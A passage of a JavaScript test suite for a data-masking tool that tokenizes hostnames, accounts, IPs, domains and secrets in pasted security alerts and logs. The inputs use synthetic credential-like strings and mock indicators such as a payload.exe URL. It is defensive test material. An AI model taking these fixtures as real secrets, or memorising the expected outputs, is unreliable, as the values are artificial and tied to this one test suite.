  { name: 'R11b review: the same with the stray quote in the first data row',
    input: 'Display Name,Account Name,Note\nZorvath Quillane,zquill,"12 inch screen\nBrimley Ostrander,bostran,plain\nCalyx Venmore,cvenm,"also 12 inch\nDrusk Hallowey,dhallo,ends"',
    gone: ['Zorvath', 'zquill', 'Brimley', 'bostran', 'Calyx', 'cvenm', 'Drusk', 'dhallo'] },
  { name: 'R11b review: a data row of words (Owner, User) does not end the table',
    input: 'Name,Role,Type\nZorvath Quillane,Member,User\nBrimley Ostrander,Owner,User\nCalyx Venmore,Member,User\nNoa Bar,Owner,User',
    gone: ['Zorvath', 'Quillane', 'Brimley', 'Ostrander', 'Calyx', 'Venmore', 'Noa Bar'], keep: ['Name,Role,Type\n', ',Owner,User'] },
  { name: 'R11b review 2: a data row of joined words (FileServer01, SvcBackup, LogonFailed) does not end the table',
    input: 'DeviceName,AccountName,ActionType\nws-fin-01,jroe,LogonSuccess\nFileServer01,SvcBackup,LogonFailed\nws-fin-02,bcole,LogonSuccess\nlab-pc-3,okatz,LogonSuccess',
    gone: ['jroe', 'SvcBackup', 'bcole', 'okatz'] },
  { name: 'R11b review 2: a line inside a multi-line cell that looks like a header does not end the table',
    input: 'TimeGenerated,AccountName,Comment\n2026-11-07T10:00:00Z,jroe,"Checked fields:\nDeviceName, AccountName, RemoteIP\nall fine"\n2026-11-07T10:01:00Z,bcole,ok\n2026-11-07T10:02:00Z,okatz,ok',
    gone: ['jroe', 'bcole', 'okatz'] },
  { name: 'R11b review: an Actor column (threat intelligence) stays readable; an Owner team and an Account plan are no person',
    input: 'Actor,Technique\nScattered Spider,T1566\nLazarus Group,T1059\nAPT29,T1078\n\nAsset,Owner,Account\nLT-0042,Network Operations,Premium\nLT-0043,Security Engineering,Standard',
    keep: ['Scattered Spider', 'Lazarus Group', 'APT29', 'Network Operations', 'Security Engineering', 'Premium', 'Standard'] },
  { name: 'R11b.4 a tab file with a User column, CRLF line ends',
    input: 'TimeGenerated\tUser\tComputer\r\n2026-11-07T10:00:00Z\tjroe\tsrv-app-01\r\n2026-11-07T10:05:00Z\tbcole\tsrv-app-02\r\n',
    gone: ['jroe', 'bcole', 'srv-app-01', 'srv-app-02'], keep: ['TimeGenerated\tUser\tComputer\r\n'] },
];


// Gaps of 8 Nov 2026, from Naor's screenshots of the mappings table (synthetic values only): servers under the customer's own
// public domain, one host written as an FQDN in a host field and bare elsewhere, and schema names taken for secrets.
// Random keys (base62, 24, 32 and 40 characters) that 1.14.9 masks with no label: synthetic, generated for the review of 1.14.10.
const KEYS_1108 = ["Wc8blmeHWYlpHVKqkn9LLdis", "7dfMUXDVjn3MibULEpcgOFsaHdpYYCI9", "Qz2mTWQYx4P7zF1wbGxo5vs7FPUiQEpCqR74tZyC", "4Jlb1lSwGivDcs4oxZtqpcNq", "yd55DatydLAz9M8B7aA1WBtFsFW1hyKz", "TebkzLTXnpK48rXIMZAerZreUvzTcIB5YzqyInot", "7OIDiLiIMJW1SWr8Twzun9VO", "ctvJ8ZBdI0czL8xpkdQ74Z43IzvR80mg", "U5v3vVZKxSehdTJnQj5POUgc7HA1PcGNQ6DUn9XJ", "M0JOG2nCLZYbGFHSAeiH3l3C", "HEVTYffpUzq9xfRbLNM4Sd9JzOWbEZ8x", "kNHRZ9p5iHJGj3ysptc9JlTerhMQNhXqrChwy7Em", "HnC0wYtOhPnSM1C8Z9GZH3O7", "PiRpDBFirW6v2Dgan3PRi3TMHPoqyPNX", "N3Cjkochhi8wRmHsZRZNTkGPz73ApPmElmhbUoYI", "ukKeBXoHIhQFOwgashiFzj3s", "NKR1woH97Us9zJVDnK4Daz5RYIiDIe8G", "ZZIPt5IG224dRe4Ijb6kvKGvCJ7KvnoVjzCX7zl0", "CneQH5AZoQFiWrGQhc3BlCTx", "GfrhqtDTqw2rC8H7FCm8g8sQdzDTHda4"];
// Naor's screenshot of 8 Nov 2026 (evening): one host as four rows. A host or account field written "name (IP)" took the IP into
// the value, four ways by the punctuation around it ("name (IP", "name (IP)" before a full stop, "name", and the IP alone after).
// The name keeps one token; the IP gets its own (release 1.14.11). Synthetic names and documentation-style addresses only.
const NAME_IP = [
  { name: 'NI the four shapes of the screenshot: one host token and one IP token',
    input: 'Hostname: PC0042XYZ (192.0.2.25\nDevice Name: PC0042XYZ (192.0.2.25).\nComputer Name: PC0042XYZ\nMachine Name: PC0042XYZ (192.0.2.25)',
    gone: ['PC0042XYZ', '192.0.2.25'], roundTrip: true,
    must: [/^Hostname: (HOST_\d+) \((IP_EXT_\d+)\nDevice Name: \1 \(\2\)\.\nComputer Name: \1\nMachine Name: \1 \(\2\)$/],
    check: (out, rows) => rows.some(r => /[()\[\]]/.test(r.key)) ? 'a mapping row holds a bracket: ' + rows.map(r => r.key).join(' | ') : '' },
  { name: 'NI brackets, a dash, a slash, a comma and an "IP:" note: the name alone is the host',
    input: 'Host Name: PC0042XYZ [192.0.2.25]\nHostname: PC0042XYZ - 192.0.2.25\nHostname: PC0042XYZ/192.0.2.25\nHostname: PC0042XYZ, 192.0.2.25\nDevice Name: PC0042XYZ (IP: 192.0.2.25)\nPC0042XYZ rebooted',
    gone: ['PC0042XYZ', '192.0.2.25'], roundTrip: true,
    must: [/^Host Name: (HOST_\d+) \[(IP_EXT_\d+)\]\nHostname: \1 - \2\nHostname: \1\/\2\nHostname: \1, \2\nDevice Name: \1 \(IP: \2\)\n\1 rebooted$/] },
  { name: 'NI an IPv6 note is cut off the host and has its own token',
    input: 'Hostname: PC0042XYZ (2001:db8::25)\nPC0042XYZ', gone: ['PC0042XYZ', '2001:db8::25'], roundTrip: true,
    must: [/^Hostname: (HOST_\d+) \(IP6_EXT_\d+\)\n\1$/] },
  { name: 'NI a public IP cut off a host field is the customer\'s (IP_EXT, as inside the value before), an indicator elsewhere stays readable',
    input: 'Hostname: PC0042XYZ (203.0.113.25:8443)\nPC0042XYZ talked to 203.0.113.25 and to 198.51.100.77', gone: ['PC0042XYZ', '203.0.113.25'], keep: ['198.51.100.77', ':8443'], roundTrip: true,
    must: [/^Hostname: (HOST_\d+) \((IP_EXT_\d+):8443\)\n\1 talked to \2 and to 198\.51\.100\.77$/] },
  { name: 'NI a placeholder before a public IP note: the IP is still hidden, as it was inside the value',
    input: 'Hostname: n/a (192.0.2.26)', keep: ['n/a'], gone: ['192.0.2.26'], mustNot: [/HOST_/] },
  { name: 'NI a DeviceName column: "name (IP)" and the bare name share one host token',
    input: 'DeviceName,AccountName\nPC0042XYZ (192.0.2.25),jdoe.fin\nPC0042XYZ,jdoe.fin', gone: ['PC0042XYZ', '192.0.2.25', 'jdoe'], roundTrip: true,
    must: [/^DeviceName,AccountName\n(HOST_\d+) \(IP_EXT_\d+\),(USER_\d+)\n\1,\2$/] },
  { name: 'NI a JSON host field and an XML WorkstationName: the bare name elsewhere is the same host',
    input: '{"DeviceName": "PC0042XYZ (192.0.2.25)", "Notes": "seen on PC0042XYZ"}\n<Data Name="WorkstationName">PC0042XYZ (192.0.2.25)</Data>',
    gone: ['PC0042XYZ', '192.0.2.25'], roundTrip: true,
    must: [/^\{"DeviceName": "(HOST_\d+) \((IP_EXT_\d+)\)", "Notes": "seen on \1"\}\n<Data Name="WorkstationName">\1 \(\2\)<\/Data>$/] },
  { name: 'NI an account field "user (IP)": one user token; its external IP is where the user came from, readable by default (pass 7e off)',
    input: 'Account Name: jdoe.fin (192.0.2.25)\nLogon by jdoe.fin from 192.0.2.25', gone: ['jdoe'], keep: ['192.0.2.25'], roundTrip: true,
    must: [/^Account Name: (USER_\d+) \(192\.0\.2\.25\)\nLogon by \1 from 192\.0\.2\.25$/] },
  { name: 'NI an account field "user (IP)" with "user-context external IPs" on: the IP is IP_EXT everywhere in the paste',
    input: 'Account Name: jdoe.fin (192.0.2.25)\nLogon by jdoe.fin from 192.0.2.25', opts: { optUserCtxIp: true }, gone: ['jdoe', '192.0.2.25'], roundTrip: true,
    must: [/^Account Name: (USER_\d+) \((IP_EXT_\d+)\)\nLogon by \1 from \2$/] },
  { name: 'NI review: a display name\'s IP note is no customer IP: the indicator elsewhere stays readable',
    input: 'Display Name: Jane Roe (198.51.100.77)\nRisky sign-in from 198.51.100.77', gone: ['Jane', 'Roe'], keep: ['198.51.100.77'] },
  { name: 'NI review: a host field whose value is itself an IP, with an IP note: both are the customer\'s, nothing readable',
    input: 'Hostname: 203.0.113.4 (198.51.100.5)\nHostname: 203.0.113.6, 203.0.113.7', gone: ['203.0.113.4', '198.51.100.5', '203.0.113.6', '203.0.113.7'], mustNot: [/HOST_/] },
  { name: 'NI review: the broadcast address and a hex word with colons are no IP note: the value is kept whole, as before',
    input: 'Hostname: PC0042XYZ (255.255.255.255)\nHostname: PC0043XYZ (dead::beef)', gone: ['PC0042XYZ', 'PC0043XYZ'], mustNot: [/IP6?_EXT/] },
  { name: 'NI review: "(IP Address: …)", "(Source IP: …)", a list of IPs and a full stop glued to the name: one host token',
    input: 'Hostname: PC0042XYZ (IP Address: 192.0.2.25)\nDevice Name: PC0042XYZ (Source IP: 192.0.2.25)\nHostname: PC0042XYZ, 192.0.2.25, 192.0.2.26\nHostname: PC0042XYZ (192.0.2.25, 192.0.2.26)\nHostname: PC0042XYZ.(192.0.2.25)\nPC0042XYZ',
    gone: ['PC0042XYZ', '192.0.2.25', '192.0.2.26'], roundTrip: true,
    must: [/^Hostname: (HOST_\d+) \(IP Address: (IP_EXT_\d+)\)\nDevice Name: \1 \(Source IP: \2\)\nHostname: \1, \2, (IP_EXT_\d+)\nHostname: \1 \(\2, \3\)\nHostname: \1\.\(\2\)\n\1$/] },
  { name: 'NI review: a Device column (no field label) with "name (IP)": the host is hidden and shares the bare name\'s token',
    input: 'Device,User\nPC0042XYZ (192.0.2.25),jdoe.fin\nPC0042XYZ,jdoe.fin', gone: ['PC0042XYZ', '192.0.2.25', 'jdoe'], roundTrip: true,
    must: [/^Device,User\n(HOST_\d+) \(IP_EXT_\d+\),(USER_\d+)\n\1,\2$/] },
  { name: 'NI review: a Computer column of a TSV with "name (IP)": the host is hidden and shares the bare name\'s token',
    input: 'Computer\tUser\nPC0044XYZ (203.0.113.9)\tjroe.ops\nPC0044XYZ\tjroe.ops', gone: ['PC0044XYZ', '203.0.113.9', 'jroe'], roundTrip: true,
    must: [/^Computer\tUser\n(HOST_\d+) \(IP_EXT_\d+\)\t(USER_\d+)\n\1\t\2$/] },
  { name: 'NI review: a pipe after the value ("Hostname: X | Severity: High"): one host token, the pipe kept',
    input: 'Hostname: PC0042XYZ | Severity: High\nHostname: PC0042XYZ (192.0.2.25) | Severity: Low\nPC0042XYZ isolated', gone: ['PC0042XYZ', '192.0.2.25'], roundTrip: true,
    must: [/^Hostname: (HOST_\d+) \| Severity: High\nHostname: \1 \(IP_EXT_\d+\) \| Severity: Low\n\1 isolated$/] },
  { name: 'NI review 2: a pipe glued inside a value is part of it, as before ("Contoso|Fabrikam" is one organization)',
    input: 'Customer Name: Contoso|Fabrikam Region: EMEA', gone: ['Contoso', 'Fabrikam'] },
  { name: 'NI review: a bold markdown label ("- **Hostname:** X"): the name written alone is hidden, the markers kept',
    input: '- **Hostname:** PC0042XYZ\n- **User Name:** jdoe.fin\n**Device Name:** PC0042XYZ (192.0.2.25)\nPC0042XYZ and jdoe.fin were isolated', gone: ['PC0042XYZ', 'jdoe', '192.0.2.25'], roundTrip: true,
    must: [/^- \*\*Hostname:\*\* (HOST_\d+)\n- \*\*User Name:\*\* (USER_\d+)\n\*\*Device Name:\*\* \1 \(IP_EXT_\d+\)\n\1 and \2 were isolated$/] },
  { name: 'NI review 2: a value in stars stays as it was: a bold place is still hidden, "*svc*" never makes "svc" a token',
    input: 'City,Department\n**Springfield**,Finance\n\nAccount Name: *svc*\nThe svc_backup job ran.', gone: ['Springfield'], keep: ['svc_backup'] },
  { name: 'NI review 2: another label before the IP note ends the value there, as before: nothing readable, nothing swallowed',
    input: 'Computer Name: reception Status: Isolated - 192.0.2.25\nreception desk\nOrganization: Northwind Region: EMEA (192.0.2.26)\nNorthwind\nAccount Name: jdoe.fin Status: Locked (192.0.2.27)\njdoe.fin\nHostname: mailgw | Owner: Jane Roe (192.0.2.28)\nmailgw',
    gone: ['reception', 'Northwind', 'jdoe', 'mailgw'], keep: ['Status: Isolated', 'Region: EMEA', 'Status: Locked', 'Owner:'],
    check: (out, rows) => { const bad = rows.filter(r => /:|\|/.test(r.key) && !/^\d|::/.test(r.key)); return bad.length ? 'a row swallowed the next field: ' + bad.map(r => r.key).join(' | ') : ''; } },
  { name: 'NI review 2: a Device, Endpoint or Agent column that holds no hosts marks no customer IP: the indicator stays readable',
    input: 'Endpoint,Status\n/api/v1/users (203.0.113.7),200\n/api/v1/items,404\nIOC 203.0.113.7', keep: ['IOC 203.0.113.7', '/api/v1/users'] },
  { name: 'NI a machine account "name$ (IP)" is the host, with the $ kept outside the token',
    input: 'Account Name: PC0042XYZ$ (192.0.2.25)\nWorkstation Name: PC0042XYZ', gone: ['PC0042XYZ', '192.0.2.25'], roundTrip: true,
    must: [/^Account Name: (HOST_\d+)\$ \(IP_EXT_\d+\)\nWorkstation Name: \1$/] },
  { name: 'NI a device name of two words with an IP note: the name written alone is the same host, not readable',
    input: "Device Name: Dana's iPhone (192.0.2.25)\nDana's iPhone synced at 10:02", gone: ['Dana', '192.0.2.25'],
    must: [/^Device Name: (HOST_\d+) \(IP_EXT_\d+\)\n\1 synced at 10:02$/] },
  { name: 'NI an FQDN with an IP note is HOST.DOMAIN, and the IP has its own token',
    input: 'Hostname: PC0042XYZ.de.fabrikam.com (192.0.2.25)\nPC0042XYZ', gone: ['PC0042XYZ', 'fabrikam', '192.0.2.25'],
    must: [/^Hostname: (HOST_\d+)\.DOMAIN_\d+ \(IP_EXT_\d+\)\n\1$/] },
  { name: 'NI a placeholder before the IP note is no host: the IP alone is tokenized',
    input: 'Hostname: unknown (192.0.2.25)', keep: ['unknown'], gone: ['192.0.2.25'], mustNot: [/HOST_/] },
  { name: 'NI a note that is not an IP is left as before: the host is still hidden',
    input: 'Hostname: PC0042XYZ (Windows 11)', gone: ['PC0042XYZ'] },
];
const GAPS_1108 = [
  // G1 A server under the customer's domain is a host, not a domain.
  { name: 'G1 servers under the labelled domain are HOST.DOMAIN; the domain keeps its one token; Restore is exact',
    input: 'DnsDomain: de.fabrikam.com\nLateral movement from wks01.de.fabrikam.com to srv02.de.fabrikam.com\nAlso seen: fra85.de.fabrikam.com, app88.de.fabrikam.com',
    gone: ['wks01', 'srv02', 'fra85', 'app88', 'fabrikam'], roundTrip: true,
    must: [/^DnsDomain: (DOMAIN_\d+)\nLateral movement from (HOST_\d+)\.\1 to (HOST_\d+)\.\1\nAlso seen: (HOST_\d+)\.\1, (HOST_\d+)\.\1$/],
    check: out => { const m = out.match(/from (HOST_\d+)\.\S+ to (HOST_\d+)\.\S+\nAlso seen: (HOST_\d+)\.\S+ (HOST_\d+)\./); return m && new Set(m.slice(1)).size === 4 ? '' : 'four servers, not four host tokens'; } },
  { name: 'G1 a server under a subdomain of the labelled domain is HOST.DOMAIN',
    input: 'UPNSuffix: fabrikam.com\nSeen on wks01.de.fabrikam.com', gone: ['wks01', 'fabrikam'], must: [/^UPNSuffix: DOMAIN_\d+\nSeen on HOST_\d+\.DOMAIN_\d+$/] },
  { name: 'G1 the bare server name later in the paste is the same host',
    input: 'DnsDomain: de.fabrikam.com\nwks01.de.fabrikam.com logged on; WKS01 then rebooted', gone: ['wks01'],
    must: [/^DnsDomain: (DOMAIN_\d+)\n(HOST_\d+)\.\1 logged on; \2 then rebooted$/] },
  { name: 'G1 names under the domain with no server-shaped first label stay one DOMAIN token',
    input: 'DnsDomain: de.fabrikam.com\nmail.de.fabrikam.com and www.de.fabrikam.com and emea.de.fabrikam.com and app.de.fabrikam.com',
    gone: ['fabrikam'], mustNot: [/HOST_/], must: [/^DnsDomain: DOMAIN_\d+\nDOMAIN_\d+ and DOMAIN_\d+ and DOMAIN_\d+ and DOMAIN_\d+$/] },
  { name: 'G1 with no label, a dotted name under a public ending stays one DOMAIN token, as before',
    input: 'Connections from wks01.northwind.com to srv02.northwind.com', mustNot: [/HOST_/], must: [/^Connections from DOMAIN_\d+ to DOMAIN_\d+$/] },
  { name: 'G1 the next paste of the case: a new server under the domain is HOST.DOMAIN with the same domain token',
    pre: ['DnsDomain: de.fabrikam.com\nwks01.de.fabrikam.com'], input: 'srv02.de.fabrikam.com restarted', must: [/^HOST_02\.DOMAIN_01 restarted$/] },
  // G2 One host: the FQDN in a host field and the bare name elsewhere share the host token.
  { name: 'G2 an FQDN in a host field is HOST.DOMAIN; the bare name in other fields and in prose is the same host',
    input: 'DeviceName: hrkiosk.de.fabrikam.com\nSourceComputer: HRKIOSK\nThe device HRKIOSK was isolated.', gone: ['hrkiosk', 'fabrikam'],
    must: [/^DeviceName: (HOST_\d+)\.DOMAIN_\d+\nSourceComputer: \1\nThe device \1 was isolated\.$/] },
  { name: 'G2 the bare name first, the FQDN after: one host token',
    input: 'Computer: HRKIOSK\nDeviceName: hrkiosk.de.fabrikam.com', gone: ['hrkiosk', 'fabrikam'], must: [/^Computer: (HOST_\d+)\nDeviceName: \1\.DOMAIN_\d+$/] },
  { name: 'G2 a DeviceName column of FQDNs beside an AccountDomain column: HOST.DOMAIN with the column\'s domain token',
    input: 'Timestamp\tDeviceName\tAccountDomain\n2026-11-01\tfra01.de.fabrikam.com\tde.fabrikam.com\n2026-11-01\tfra02.de.fabrikam.com\tde.fabrikam.com',
    gone: ['fra01', 'fra02', 'fabrikam'], roundTrip: true,
    must: [/^Timestamp\tDeviceName\tAccountDomain\n2026-11-01\t(HOST_\d+)\.(DOMAIN_\d+)\t\2\n2026-11-01\t(HOST_\d+)\.\2\t\2$/],
    check: out => { const m = out.match(/\t(HOST_\d+)\.\S+\t\S+\n\S+\t(HOST_\d+)\./); return m && m[1] !== m[2] ? '' : 'two hosts, one token'; } },
  { name: 'G2 a host saved whole by an earlier paste keeps its token (same value, same token)', poison: [['hrkiosk.de.fabrikam.com', 'HOST']],
    input: 'DeviceName: hrkiosk.de.fabrikam.com', must: [/^DeviceName: HOST_01$/] },
  { name: 'G2 a public service in a host field stays readable (rule 9)', input: 'DeviceName: docs.google.com', exact: true },
  { name: 'G2 an IP in a host field is not split', input: 'DeviceName: 192.0.2.40', mustNot: [/HOST_\d+\.DOMAIN/] },
  // G3 Schema and setting names are not secrets (Defender, TVM, MDI field names).
  { name: 'G3 Defender column names in a KQL project line stay readable',
    input: 'DeviceProcessEvents\n| project Timestamp, DeviceName, InitiatingProcessVersionInfoProductVersion, InitiatingProcessVersionInfoInternalFileName, InitiatingProcessVersionInfoOriginalFileName, InitiatingProcessVersionInfoFileDescription',
    exact: true },
  { name: 'G3 setting names with digits as JSON keys stay readable',
    input: '{"SchUseStrongCrypto35Wow6432":"1","SystemDefaultTlsVersions40Wow6432":"1","Log4jLocalScanVulnerable":"false","Log4JEnvironmentVariableMitigation":"N/A","OfficeMacroWin32ApiCalls":"2"}',
    exact: true },
  { name: 'G3 MDI field names stay readable, also in camelCase',
    input: 'IsResourceAccountTrustedForUnconstrainedDelegation: False\nDestinationComputerOperatingSystemVersion: 10.0 (20348)\nsourceAccountLastLogonToSourceComputerTime: 2026-11-01T10:00:00Z',
    exact: true },
  { name: 'G3 a random-looking key beside them is still a secret',
    input: 'OfficeMacroWin32ApiCalls: 2\nkey Xk9mPq2LrT5vWz8NcB4hJ6yD\nblob Qw7/9tR2Zp//Lk9Xv4Nm/B8sHc3X', gone: ['Xk9mPq2LrT5vWz8NcB4hJ6yD', 'Qw7/9tR2Zp//Lk9Xv4Nm/B8sHc3X'], keep: ['OfficeMacroWin32ApiCalls: 2'] },
  { name: 'G3 a random string with a few word-like humps is still a secret', input: 'token=AbcXyz9QwErTy7UiOp3AsDf5GhJk', gone: ['AbcXyz9QwErTy7UiOp3AsDf5GhJk'] },
  // From the independent review of 1.14.10 (round 2), on the patch as it came.
  { name: 'G review: passphrases and random keys with no label are still secrets (as in 1.14.9)',
    input: 'set DEPLOYCRED=WelcomeToContosoPortal2024\nrunas /user:admin /savecred WelcomeToContosoPortal2024\n-Credential SummerVacationInEilatBeach2024\nX-Custom-Auth: SummerVacationInEilatBeach2024\ncurl -H "X-Tenant-Auth: Bul1v1Aoe8X6pgzykh4UHEeAvGidbbzf"\n@{k="JV7OpzBWsdyuSsfi4yQPZ6ej"}\nblob CorrectHorseBatteryStaple42',
    gone: ['WelcomeToContosoPortal2024', 'SummerVacationInEilatBeach2024', 'Bul1v1Aoe8X6pgzykh4UHEeAvGidbbzf', 'JV7OpzBWsdyuSsfi4yQPZ6ej', 'CorrectHorseBatteryStaple42'] },
  { name: 'G review: 20 random keys of 24, 32 and 40 characters that 1.14.9 masks are still masked', input: KEYS_1108.map(k => 'blob ' + k).join('\n'), gone: KEYS_1108 },
  { name: 'G review: a server name the case already holds whole keeps its token in the next paste',
    pre: ['Connection to srv01.fabrikam.com from 203.0.113.9\nUPNSuffix: emea01.fabrikam.com'], input: 'DnsDomain: fabrikam.com\nLogon on srv01.fabrikam.com\nKerberos ticket for emea01.fabrikam.com',
    mustNot: [/HOST_/], must: [/^DnsDomain: DOMAIN_\d+\nLogon on DOMAIN_01\nKerberos ticket for DOMAIN_02$/] },
  { name: 'G review: a bare Domain: label (a DNS alert\'s queried domain) makes no customer host; nor a look-alike domain of the org',
    terms: 'Fabrikam = ORG', pre: ['Phishing link https://fabrikam-invoices.net/pay'], input: 'Domain: update-check.net\nURL: http://cdn01.update-check.net/payload.exe\nBeacon to c2-01.fabrikam-invoices.net',
    mustNot: [/HOST_/] },
  { name: 'G review: a word as the first label of a host field\'s FQDN stays one token: the word in prose stays',
    pre: ['dhost=proxy.fabrikam.com\ncheck proxy logs'], input: 'the proxy returned 403; the printer and the firewall too', exact: true },
  { name: 'G review 3: passphrases of words with a number inside or at the end are still secrets (as in 1.14.9)',
    input: 'Name,ClientSecret,Expires\nApp01,Welcome2024AzureTenantAccount,2026-12-01\nsetx AZURE_CLIENT_SECRET Defender2025PortalAdminKey /M\nPassword ServicePrincipalSecretV2025\npwd TenantAdminPasswordSha256\napi_key BackupServiceAccount2024Pass\nAccountKey MicrosoftAzureCloudTenant1234Key\nblob AzureTenantServiceAdminX2025',
    gone: ['Welcome2024AzureTenantAccount', 'Defender2025PortalAdminKey', 'ServicePrincipalSecretV2025', 'TenantAdminPasswordSha256', 'BackupServiceAccount2024Pass', 'MicrosoftAzureCloudTenant1234Key', 'AzureTenantServiceAdminX2025'] },
  { name: 'G review 3: a role or service word as a host field\'s first label stays with its domain: the word in prose stays',
    pre: ['DeviceName: app.fabrikam.com\nDeviceName: sql.fabrikam.com\nDeviceName: wiki.fabrikam.com\nDeviceName: helpdesk.fabrikam.com'], input: 'Defender blocked the app on the laptop. The sql service, the wiki and the helpdesk restarted. Office app updated.', exact: true },
  { name: 'G review: a host field\'s FQDN restores in the letter case it was written in',
    input: 'DeviceName: WS-FIN-07.Corp.Contoso.COM', gone: ['WS-FIN-07', 'Contoso'], roundTrip: true, must: [/^DeviceName: HOST_\d+\.DOMAIN_\d+$/] },
];

// R12 (1.15.0): one field dictionary for every format. Item 8 first (Naor's MDI SAMR paste of 8 Nov 2026, reproduced by the planning
// chat on 1.14.11 with synthetic values): invisible format characters are never part of a value or a mapping key, and MDI alert labels
// written with " - ".
const WJ = '\u2060';
const FMT_CLASS_RE = /[\u00AD\u200B-\u200D\u2060\uFEFF]/;
const noFmtKey = (out, rows) => { const bad = rows.filter(r => FMT_CLASS_RE.test(r.key)); return bad.length ? 'a mapping key holds a format character: ' + bad.map(r => JSON.stringify(r.key)).join(' | ') : ''; };
const R12 = [
  { name: 'R12.8 a word joiner after "name (IP)": one host token, the IP its own token, the joiner kept outside both',
    input: 'Source Host Name - PC07-ABCD (192.0.2.25)' + WJ + '\nPC07-ABCD was isolated.', gone: ['PC07-ABCD', '192.0.2.25'], roundTrip: true, check: noFmtKey,
    must: [/^Source Host Name - (HOST_\d+) \((IP_EXT_\d+)\)\u2060\n\1 was isolated\.$/] },
  { name: 'R12.8 a display name with a trailing joiner: one NAME token, the one of the name written alone',
    input: 'Display Name: Dana Roe' + WJ + '\nDana Roe signed in.', gone: ['Dana', 'Roe'], roundTrip: true, check: noFmtKey,
    must: [/^Display Name: (NAME_\d+)\u2060\n\1 signed in\.$/] },
  { name: 'R12.8 an account with a trailing joiner: one USER token, no mapping key holds the joiner',
    input: 'Account Name: jroe.fin' + WJ + '\nUser: jroe.fin', gone: ['jroe'], roundTrip: true, check: noFmtKey,
    must: [/^Account Name: (USER_\d+)\u2060\nUser: \1$/] },
  { name: 'R12.8 a joiner INSIDE a value masks the whole value (R12 review finding 2): one host token, the joiner out of the key, the bare name the same host',
    // Since 1.15.6 (R17, paste cleanup) the token stands for the whole value, the joiner inside it too (before, it was written after the token).
    input: 'Source Host Name - PC07-AB' + WJ + 'CD\nPC07-ABCD rebooted', gone: ['PC07-AB', 'PC07-ABCD'], check: noFmtKey, must: [/^Source Host Name - (HOST_\d+)\n\1 rebooted$/] },
  ...['\u200B', '\u200C', '\u200D', '\u2060', '\uFEFF', '\u00AD'].map(ch => ({
    name: 'R12.8 U+' + ch.charCodeAt(0).toString(16).toUpperCase().padStart(4, '0') + ' after a host value and an account value: kept in the text, never in a key',
    input: 'Hostname: PC07-ABCD' + ch + '\nUser Name: jroe.fin' + ch + '\nPC07-ABCD and jroe.fin', gone: ['PC07-ABCD', 'jroe'], roundTrip: true, check: noFmtKey,
    must: [new RegExp('^Hostname: (HOST_\\d+)' + ch + '\\nUser Name: (USER_\\d+)' + ch + '\\n\\1 and \\2$')] })),
  { name: 'R12.8 a joiner before a value: kept before the token, never in a key',
    input: 'Hostname: ' + WJ + 'PC07-ABCD\nPC07-ABCD', gone: ['PC07-ABCD'], roundTrip: true, check: noFmtKey, must: [/^Hostname: \u2060(HOST_\d+)\n\1$/] },
  { name: 'R12.8 domain\\user with a trailing joiner: DOMAIN\\USER, the joiner after them',
    input: 'Logged on: CONTOSO\\jroe.fin' + WJ + ' at 10:00\nUser: jroe.fin', gone: ['jroe', 'CONTOSO'], check: noFmtKey, must: [/^Logged on: DOMAIN_\d+\\(USER_\d+)\u2060 at 10:00\nUser: \1$/] },
  { name: 'R12.8 an entity list value with a joiner: the account is USER, no key holds the joiner',
    input: 'Entities - 1, Name:jroe.fin' + WJ + ', NTDomain:CONTOSO, Type:account\njroe.fin signed in', gone: ['jroe', 'CONTOSO'], check: noFmtKey,
    must: [/Name:(USER_\d+)\u2060, NTDomain:DOMAIN_\d+, Type:account\n\1 signed in$/] },
  { name: 'R12.8 MDI labels written with " - ": the account after "User on source device" is USER, the title stays',
    input: 'User on source device - jroe | Title: Sales Rep\njroe signed in', gone: ['jroe'], keep: ['| Title: Sales Rep'], roundTrip: true,
    must: [/^User on source device - (USER_\d+) \| Title: Sales Rep\n\1 signed in$/] },
  { name: 'R12.8 MDI labels written with " - ": source and destination devices, the domain controller and the target account',
    input: 'Source device - reception-pc\nDestination device - fin-share\nDomain controller - nwdc\nTarget account - svc.backup\nreception-pc reached fin-share and nwdc as svc.backup',
    gone: ['reception-pc', 'fin-share', 'nwdc', 'svc.backup'], roundTrip: true,
    must: [/^Source device - (HOST_\d+)\nDestination device - (HOST_\d+)\nDomain controller - (HOST_\d+)\nTarget account - (USER_\d+)\n\1 reached \2 and \3 as \4$/] },
  { name: 'R12.8 the MDI SAMR alert as the portal copies it: entity links end with a word joiner',
    input: 'User and group membership reconnaissance (SAMR)\njroe on PC07-ABCD sent suspicious SAMR queries to DC01-XYZ\nSource Host Name - PC07-ABCD (192.0.2.25)' + WJ +
      '\nUser on source device - jroe' + WJ + ' | Title: Sales Rep\nDomain controller - DC01-XYZ (192.0.2.10)' + WJ + '\nDisplay name - Jordan Roe' + WJ,
    gone: ['jroe', 'PC07-ABCD', 'DC01-XYZ', '192.0.2.25', '192.0.2.10', 'Jordan'], keep: ['User and group membership reconnaissance (SAMR)', '| Title: Sales Rep'], roundTrip: true, check: noFmtKey,
    must: [/^User and group membership reconnaissance \(SAMR\)\n(USER_\d+) on (HOST_\d+) sent suspicious SAMR queries to (HOST_\d+)\nSource Host Name - \2 \((IP_EXT_\d+)\)\u2060\nUser on source device - \1\u2060 \| Title: Sales Rep\nDomain controller - \3 \((IP_EXT_\d+)\)\u2060\nDisplay name - NAME_\d+\u2060$/] },
  { name: 'R12.8 a credential value with a format character after it (a pass outside the field readers): one-way token, the character kept after it, no key holds it',
    input: 'password=Winter2026!' + WJ + ' next\nsecret: Qx7Rt2Lp9Wz4​', gone: ['Winter2026', 'Qx7Rt2Lp9Wz4'], check: noFmtKey,
    must: [/^password=SECRET_\d+⁠ next\nsecret: SECRET_\d+​$/] },
  { name: 'R12.8 format characters in plain text stay byte for byte',
    input: 'Zero\u200Bwidth break, soft\u00ADhyphen and a joiner' + WJ + ' stay; the link https://docs.google.com/forms/d/e/1FAIpQLSdQ2x/viewform' + WJ + 'next', exact: true },

  // Items 1 to 4: the structure layer and the field dictionary.
  { name: 'R12.1 a Sentinel incidents JSON: an entity\'s Name beside UPNSuffix is USER, Owner.assignedTo NAME, the same tokens in prose, the JSON valid',
    input: '[\n  {\n    "Title": "Suspicious inbox manipulation rule",\n    "Owner": { "assignedTo": "Ksenia Varga", "email": "ksenia.varga@contoso.example" },\n    "Entities": [ { "HostName": "ws-fin-07", "DnsDomain": "corp.contoso.local" }, { "Name": "h.roe", "UPNSuffix": "corp.contoso.local" } ]\n  }\n]\nKsenia Varga asked h.roe to check ws-fin-07.',
